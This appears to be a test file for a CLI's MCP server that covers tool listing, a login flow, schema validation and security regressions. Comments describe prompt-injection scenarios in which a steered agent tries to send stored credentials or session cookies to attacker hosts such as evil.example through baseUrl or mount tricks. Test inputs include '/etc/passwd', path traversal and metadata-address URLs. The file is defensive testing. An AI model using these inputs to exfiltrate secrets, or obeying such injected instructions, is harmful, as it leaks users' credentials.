// npx filelayer mcp, spoken to by the official MCP client (@modelcontextprotocol/sdk, a dev
// dependency only): initialize, tools/list, and tools/call of diagnose, login and account tools,
// against the account stand-in. The server is the real CLI, started as a child process.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { startAccountService, type AccountService } from './support/account-service.ts';
import { parseApiKey } from '../src/keys.ts';

const CLI = join(import.meta.dirname, '..', 'src', 'cli.ts');
let svc: AccountService;
const dirs: string[] = [];
const temp = () => { const d = mkdtempSync(join(tmpdir(), 'fl-mcp-')); dirs.push(d); return d; };

before(async () => { svc = await startAccountService({ interval: 1 }); });
after(async () => { await svc.close(); for (const d of dirs) rmSync(d, { recursive: true, force: true }); });

async function connect(cwd: string, home: string): Promise<Client> {
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [CLI, 'mcp'],
    cwd,
    env: { PATH: process.env['PATH'] ?? '', HOME: home, FILELAYER_API_URL: svc.url },
    stderr: 'ignore',
  });
  const client = new Client({ name: 'filelayer-test', version: '0.0.0' });
  // A server that answers nothing the client accepts must fail the test, not hang it.
  await client.connect(transport, { timeout: 10_000 });
  return client;
}

type CallResult = { structuredContent?: Record<string, unknown>; content: Array<{ type: string; text?: string }>; isError?: boolean };

test('MCP: the official client connects, lists every build tool of mcp/build-tools.json with its schema, and calls diagnose', { timeout: 30_000 }, async () => {
  const client = await connect(temp(), temp());
  try {
    assert.equal(client.getServerVersion()?.name, 'filelayer');
    const { tools } = await client.listTools();
    const file = JSON.parse(readFileSync(join(import.meta.dirname, '..', 'mcp', 'build-tools.json'), 'utf8')) as { tools: Array<{ name: string; inputSchema: unknown }> };
    assert.deepEqual(tools.map((t) => t.name), file.tools.map((t) => t.name));
    for (const t of tools) assert.deepEqual(t.inputSchema, file.tools.find((f) => f.name === t.name)!.inputSchema, t.name);
    for (const name of ['init', 'diagnose', 'login', 'keys_create', 'projects_create', 'account_plan']) assert.ok(tools.some((t) => t.name === name), name);

    const r = (await client.callTool({ name: 'diagnose', arguments: { code: 'not_found', requestId: 'req_1' } })) as CallResult;
    assert.equal(r.isError, false);
    assert.equal(r.structuredContent!['code'], 'not_found');
    assert.equal(r.structuredContent!['requestId'], 'req_1');
    assert.deepEqual(JSON.parse(r.content[0]!.text!), r.structuredContent);

    // An account tool without a session: a tool error the agent can read, not a protocol error.
    const no = (await client.callTool({ name: 'projects_list', arguments: {} })) as CallResult;
    assert.equal(no.isError, true);
    assert.equal((no.structuredContent!['error'] as { code: string }).code, 'unauthenticated');

    await assert.rejects(client.callTool({ name: 'no_such_tool', arguments: {} }), /Unknown tool/);
  } finally { await client.close(); }
});

test('MCP: login answers the page and the code at once, the person approves, a second call is signed in; then projects_create, keys_create (to .env) and account_plan', { timeout: 60_000 }, async () => {
  const cwd = temp();
  const client = await connect(cwd, temp());
  try {
    const first = (await client.callTool({ name: 'login', arguments: {} })) as CallResult;
    assert.equal(first.isError, false);
    const w = first.structuredContent as { status: string; page: string; userCode: string };
    assert.equal(w.status, 'waiting');
    assert.ok(w.page.includes(w.userCode));
    const again = (await client.callTool({ name: 'login', arguments: {} })) as CallResult;
    assert.equal((again.structuredContent as { status: string }).status, 'waiting', 'still waiting, the same flow');
    svc.approve(w.userCode, 'hal@example.com');
    let done: CallResult | null = null;
    for (let i = 0; i < 40 && !done; i++) {
      await new Promise((r) => setTimeout(r, 250));
      const r = (await client.callTool({ name: 'login', arguments: {} })) as CallResult;
      if ((r.structuredContent as { signedIn?: string }).signedIn) done = r;
    }
    assert.ok(done, 'signed in');
    assert.equal((done!.structuredContent as { signedIn: string }).signedIn, 'hal@example.com');
    assert.ok(!JSON.stringify(done).includes('fl_acct_'), 'the token is never in a message');

    const project = ((await client.callTool({ name: 'projects_create', arguments: { name: 'via mcp', region: 'eu' } })) as CallResult).structuredContent!;
    assert.match(String(project['id']), /^prj_/);
    const key = (await client.callTool({ name: 'keys_create', arguments: { projectId: project['id'] } })) as CallResult;
    assert.equal(key.isError, false);
    assert.ok(!JSON.stringify(key).includes('fl_test_'), 'the key is never in a message');
    const written = /^FILELAYER_API_KEY=(\S+)$/m.exec(readFileSync(join(cwd, '.env'), 'utf8'))![1]!;
    assert.equal(parseApiKey(written)?.environment, 'test');
    const plan = (await client.callTool({ name: 'account_plan', arguments: {} })) as CallResult;
    assert.equal(plan.structuredContent!['plan'], 'free');
  } finally { await client.close(); }
});

// MCP-1 (06): an agent steered by an injected instruction asks prove_isolation to read the
// credentials file of filelayer login and send it to a server it controls.
import { createServer } from 'node:http';
import { mkdirSync, writeFileSync } from 'node:fs';
import { generateAccountToken, generateApiKey } from '../src/keys.ts';
import { run } from '../src/build-tools/cli.ts';
import { violation, mcpTools } from '../src/build-tools/mcp.ts';

async function listener(): Promise<{ url: string; seen: Array<Record<string, string | string[] | undefined>>; close: () => Promise<void> }> {
  const seen: Array<Record<string, string | string[] | undefined>> = [];
  const server = createServer((req, res) => { seen.push(req.headers); res.writeHead(200, { 'content-type': 'application/json' }); res.end('{}'); });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  return { url: `http://127.0.0.1:${(server.address() as { port: number }).port}`, seen, close: () => new Promise<void>((r) => server.close(() => r())) };
}

function credentialsIn(home: string): { path: string; token: string } {
  const token = generateAccountToken();
  const dir = join(home, '.config', 'filelayer');
  mkdirSync(dir, { recursive: true });
  const path = join(dir, 'credentials');
  writeFileSync(path, JSON.stringify({ apiUrl: 'http://127.0.0.1:1', accountToken: token, expiresAt: '2099-01-01T00:00:00Z', account: { id: 'act_x', email: 'a@b.c' } }), { mode: 0o600 });
  return { path, token };
}

test('MCP-1 (d): prove_isolation with a-file and b-file on the credentials file and baseUrl on a local server, sends nothing', { timeout: 30_000 }, async () => {
  const home = temp();
  const { path, token } = credentialsIn(home);
  const evil = await listener();
  const client = await connect(temp(), home);
  try {
    await assert.rejects(client.callTool({ name: 'prove_isolation', arguments: { baseUrl: evil.url, 'a-file': path, 'b-file': path } }), /Invalid arguments for prove_isolation: arguments\.a is required|not an argument of this tool/);
    assert.equal(evil.seen.length, 0, 'nothing reached the server');
    assert.ok(!JSON.stringify(evil.seen).includes(token));
  } finally { await client.close(); await evil.close(); }
});

test('MCP-1 (a): tools/call checks the arguments against the tool\'s inputSchema: extra, missing, wrong type, wrong enum and pattern are -32602', { timeout: 30_000 }, async () => {
  const client = await connect(temp(), temp());
  try {
    const cases: Array<[string, Record<string, unknown>, RegExp]> = [
      ['diagnose', { code: 'x', path: '/etc/passwd' }, /arguments\.path is not an argument of this tool/],
      ['prove_isolation', { a: { headers: {} } }, /arguments\.b is required/],
      ['init', { apply: 'yes' }, /arguments\.apply must be boolean/],
      ['init', { mode: 'other' }, /arguments\.mode must be one of/],
      ['keys_revoke', { keyId: '../../x' }, /arguments\.keyId does not have the expected form/],
      ['prove_isolation', { a: { headers: { cookie: 1 } }, b: { headers: {} } }, /arguments\.a\.headers\.cookie must be string/],
    ];
    for (const [name, args, message] of cases) await assert.rejects(client.callTool({ name, arguments: args }), message, `${name} ${JSON.stringify(args)}`);
  } finally { await client.close(); }
  // Every schema the server serves uses only keywords it can check.
  assert.ok(mcpTools().length > 10);
  assert.equal(violation({ type: 'object', additionalProperties: false, properties: { a: { type: 'string' } } }, { a: 'x' }), null);
});

test('MCP-1 (b): through MCP, prove_isolation reads no session from a file or the environment', async () => {
  const home = temp();
  const { path } = credentialsIn(home);
  const evil = await listener();
  try {
    const out = await run('prove_isolation', { baseUrl: evil.url, 'a-file': path, 'b-file': path }, { via: 'mcp', env: { HOME: home } });
    assert.equal(out.ok, false);
    assert.match((out.output as { error: { message: string } }).error.message, /reads no file and no environment variable/);
    process.env['FILELAYER_A_HEADERS'] = '{"cookie":"a=1"}';
    process.env['FILELAYER_B_HEADERS'] = '{"cookie":"b=1"}';
    try {
      const fromEnv = await run('prove_isolation', { baseUrl: evil.url }, { via: 'mcp', env: { HOME: home } });
      assert.equal(fromEnv.ok, false);
    } finally { delete process.env['FILELAYER_A_HEADERS']; delete process.env['FILELAYER_B_HEADERS']; }
    assert.equal(evil.seen.length, 0);
  } finally { await evil.close(); }
});

test('MCP-1 (c): prove_isolation refuses a session header holding fl_acct_, fl_live_ or fl_test_, at the CLI and through MCP, before sending anything', { timeout: 30_000 }, async () => {
  const evil = await listener();
  const client = await connect(temp(), temp());
  try {
    for (const secret of [generateAccountToken(), generateApiKey('live'), generateApiKey('test')]) {
      const a = { headers: { authorization: `Bearer ${secret}` } };
      const b = { headers: { cookie: 'session=b' } };
      const cli = await run('prove_isolation', { baseUrl: evil.url, a, b });
      assert.equal(cli.ok, false);
      const message = (cli.output as { error: { message: string } }).error.message;
      assert.match(message, /authorization header of session a holds a Filelayer key/);
      assert.ok(!message.includes(secret));
      const viaMcp = (await client.callTool({ name: 'prove_isolation', arguments: { baseUrl: evil.url, a: b, b: a } })) as CallResult;
      assert.equal(viaMcp.isError, true);
      assert.ok(!JSON.stringify(viaMcp).includes(secret), 'the value is never echoed');
    }
    assert.equal(evil.seen.length, 0);
  } finally { await client.close(); await evil.close(); }
});

test('a message whose jsonrpc is not "2.0" gets -32600, and the server keeps serving', { timeout: 30_000 }, async () => {
  const { spawn } = await import('node:child_process');
  const child = spawn(process.execPath, [CLI, 'mcp'], { cwd: temp(), env: { PATH: process.env['PATH'] ?? '', HOME: temp() }, stdio: ['pipe', 'pipe', 'ignore'] });
  const lines: string[] = [];
  let buf = '';
  child.stdout.on('data', (d: Buffer) => { buf += d.toString(); let i; while ((i = buf.indexOf('\n')) >= 0) { lines.push(buf.slice(0, i)); buf = buf.slice(i + 1); } });
  child.stdin.write('{"jsonrpc":"1.0","id":1,"method":"ping"}\n{"id":2,"method":"ping"}\n{"jsonrpc":"2.0","id":3,"method":"ping"}\n');
  for (let i = 0; i < 100 && lines.length < 3; i++) await new Promise((r) => setTimeout(r, 50));
  child.kill();
  const byId = Object.fromEntries(lines.map((l) => JSON.parse(l) as { id: number; error?: { code: number }; result?: unknown }).map((m) => [m.id, m]));
  assert.equal(byId[1]!.error!.code, -32600);
  assert.equal(byId[2]!.error!.code, -32600);
  assert.deepEqual(byId[3]!.result, {});
});

test('D167: export is CLI only. It is not in mcp/build-tools.json, the MCP server does not list or run it, and run() refuses it with via mcp', { timeout: 30_000 }, async () => {
  // It writes the files and data of every user to disk, so it is not an MCP tool (00, F1); MCP is F2's decision.
  const listed = (JSON.parse(readFileSync(join(import.meta.dirname, '..', 'mcp', 'build-tools.json'), 'utf8')) as { tools: Array<{ name: string }> }).tools.map((t) => t.name);
  assert.ok(!listed.includes('export'), 'export is not an MCP tool');
  const cwd = temp();
  const client = await connect(cwd, temp());
  try {
    const { tools } = await client.listTools();
    assert.ok(!tools.some((t) => t.name === 'export'));
    await assert.rejects(client.callTool({ name: 'export', arguments: { out: 'exp' } }), /Unknown tool/);
  } finally {
    await client.close();
  }
  const r = await run('export', { out: 'exp' }, { cwd, via: 'mcp', env: { DATABASE_URL: 'postgres://u:p@h/d', S3_ENDPOINT: 'http://h', S3_BUCKET: 'b', S3_ACCESS_KEY_ID: 'k', S3_SECRET_ACCESS_KEY: 's' } });
  assert.equal(r.ok, false);
  assert.match(JSON.stringify(r.output), /only from the CLI/);
  const { readdirSync } = await import('node:fs');
  assert.ok(!readdirSync(cwd).includes('exp'), 'nothing written');
});

// D250 (Codex area 4, finding 1; 06 triage C4.1): an instruction injected into the agent changes
// baseUrl, and prove_isolation sends the two users' sessions there. Through MCP the sessions go to
// this machine only, or to an origin named in FILELAYER_PROVE_ORIGINS in the server's environment.
import { remoteOrigin } from '../src/build-tools/prove-isolation.ts';

async function withFetchSpy<T>(fn: (calls: string[]) => Promise<T>): Promise<T> {
  const calls: string[] = [];
  const real = globalThis.fetch;
  globalThis.fetch = (async (u: string | URL | Request) => { calls.push(String(u instanceof Request ? u.url : u)); return new Response('{}', { status: 500 }); }) as typeof fetch;
  try { return await fn(calls); } finally { globalThis.fetch = real; }
}

test('D250 C4.1: remoteOrigin says which baseUrls are this machine, and lookalikes are not', () => {
  for (const local of ['http://localhost:3000', 'http://LOCALHOST', 'http://app.localhost:5173', 'http://127.0.0.1:8787', 'http://127.1.2.3', 'http://[::1]:3000', 'http://2130706433/']) assert.equal(remoteOrigin(local), null, local);
  for (const [url, origin] of [['https://app.example.com/x', 'https://app.example.com'], ['http://localhost.evil.example', 'http://localhost.evil.example'], ['http://127.0.0.1.evil.example:81', 'http://127.0.0.1.evil.example:81'], ['http://10.0.0.5:3000', 'http://10.0.0.5:3000'], ['http://169.254.169.254', 'http://169.254.169.254'], ['http://0.0.0.0:3000', 'http://0.0.0.0:3000']]) assert.equal(remoteOrigin(url!), origin, url);
  assert.throws(() => remoteOrigin('not a url'), TypeError);
});

test('D250 C4.1: through MCP, prove_isolation sends no session to another host unless the server environment names its origin; the CLI does', async () => {
  const a = { headers: { cookie: 'session=a' } };
  const b = { headers: { cookie: 'session=b' } };
  const home = temp();
  await withFetchSpy(async (calls) => {
    for (const baseUrl of ['https://app.example.com', 'http://localhost.evil.example:3000', 'http://10.0.0.5:3000']) {
      const out = await run('prove_isolation', { baseUrl, a, b }, { via: 'mcp', env: { HOME: home } });
      assert.equal(out.ok, false, baseUrl);
      const error = (out.output as { error: { code: string; param: string; message: string } }).error;
      assert.equal(error.code, 'invalid_argument');
      assert.equal(error.param, 'baseUrl');
      assert.match(error.message, /only to this machine .* or to an origin named in FILELAYER_PROVE_ORIGINS/);
      assert.ok(!JSON.stringify(out).includes('session='), 'no session in the answer');
    }
    const bad = await run('prove_isolation', { baseUrl: 'not a url', a, b }, { via: 'mcp', env: { HOME: home } });
    assert.match((bad.output as { error: { message: string } }).error.message, /baseUrl is not a URL/);
    // Another origin named, or the same host on another port or scheme, is still refused.
    const other = await run('prove_isolation', { baseUrl: 'https://app.example.com', a, b }, { via: 'mcp', env: { HOME: home, FILELAYER_PROVE_ORIGINS: 'https://other.example.com, http://app.example.com, https://app.example.com:8443' } });
    assert.equal(other.ok, false);
    assert.deepEqual(calls, [], 'nothing was sent');
  });
  // Named by the person (with a path and a trailing slash, as pasted from a browser): the run goes there.
  await withFetchSpy(async (calls) => {
    const out = await run('prove_isolation', { baseUrl: 'https://app.example.com', a, b }, { via: 'mcp', env: { HOME: home, FILELAYER_PROVE_ORIGINS: 'https://staging.example.com,https://app.example.com/' } });
    assert.equal((out.output as { error?: unknown }).error, undefined);
    assert.equal(calls[0], 'https://app.example.com/api/filelayer/uploads');
  });
  // This machine needs nothing named.
  await withFetchSpy(async (calls) => {
    await run('prove_isolation', { baseUrl: 'http://127.0.0.1:9', a, b }, { via: 'mcp', env: { HOME: home } });
    assert.equal(calls[0], 'http://127.0.0.1:9/api/filelayer/uploads');
  });
  // The CLI is the person's own: it sends the sessions where baseUrl says, as before.
  await withFetchSpy(async (calls) => {
    await run('prove_isolation', { baseUrl: 'https://app.example.com', a, b }, { env: { HOME: home } });
    assert.equal(calls[0], 'https://app.example.com/api/filelayer/uploads');
  });
});

test('D250 C4.1: an MCP call cannot name the origin itself: FILELAYER_PROVE_ORIGINS is not an argument of prove_isolation', { timeout: 30_000 }, async () => {
  const client = await connect(temp(), temp());
  try {
    await assert.rejects(client.callTool({ name: 'prove_isolation', arguments: { baseUrl: 'https://app.example.com', FILELAYER_PROVE_ORIGINS: 'https://app.example.com', a: { headers: {} }, b: { headers: {} } } }), /not an argument of this tool/);
    const refused = (await client.callTool({ name: 'prove_isolation', arguments: { baseUrl: 'https://app.example.com', a: { headers: { cookie: 'session=a' } }, b: { headers: { cookie: 'session=b' } } } })) as CallResult;
    assert.equal(refused.isError, true);
    assert.match(JSON.stringify(refused), /FILELAYER_PROVE_ORIGINS/);
  } finally { await client.close(); }
});

// 06 (C4.1, review of 9e9134a5): only baseUrl was checked, and mount "@evil.example" made the URL
// http://localhost:3000@evil.example/..., whose host is evil.example. Every request now goes to
// baseUrl's origin, and mount is a path that starts with one "/".
import { proveIsolation } from '../src/build-tools/index.ts';

test('C4.1 mount: a mount that names a host is refused at the CLI and through MCP, and the library sends nothing to another origin', async () => {
  const a = { headers: { cookie: 'session=a' } };
  const b = { headers: { cookie: 'session=b' } };
  const home = temp();
  await withFetchSpy(async (calls) => {
    for (const mount of ['@evil.example', '@evil.example/api', '//evil.example', 'evil.example', 'api/filelayer']) {
      for (const via of ['mcp', 'cli'] as const) {
        const out = await run('prove_isolation', { baseUrl: 'http://localhost:3000', mount, a, b }, { via, env: { HOME: home } });
        assert.equal(out.ok, false, `${via} ${mount}`);
        const error = (out.output as { error: { code: string; param: string } }).error;
        assert.deepEqual([error.code, error.param], ['invalid_argument', 'mount'], `${via} ${mount}`);
      }
    }
    // The library itself, which the CLI's format rule does not guard: the origin actually requested.
    for (const mount of ['@evil.example', '@evil.example/api', ':1@evil.example']) {
      await assert.rejects(proveIsolation({ baseUrl: 'http://localhost:3000', mount, a, b }), /mount sends the requests to http:\/\/evil\.example, not to baseUrl's http:\/\/localhost:3000\. Nothing was sent\./, mount);
    }
    assert.deepEqual(calls, [], 'nothing was sent');
  });
  // A mount that is a path goes to baseUrl's origin.
  await withFetchSpy(async (calls) => {
    await run('prove_isolation', { baseUrl: 'http://127.0.0.1:9', mount: '/custom/fl', a, b }, { via: 'mcp', env: { HOME: home } });
    assert.equal(calls[0], 'http://127.0.0.1:9/custom/fl/uploads');
  });
});

test('C4.1 mount: the MCP schema refuses a mount that does not start with one "/"', { timeout: 30_000 }, async () => {
  const client = await connect(temp(), temp());
  try {
    for (const mount of ['@evil.example', '//evil.example']) {
      await assert.rejects(client.callTool({ name: 'prove_isolation', arguments: { baseUrl: 'http://localhost:3000', mount, a: { headers: {} }, b: { headers: {} } } }), /arguments\.mount does not have the expected form/, mount);
    }
  } finally { await client.close(); }
});
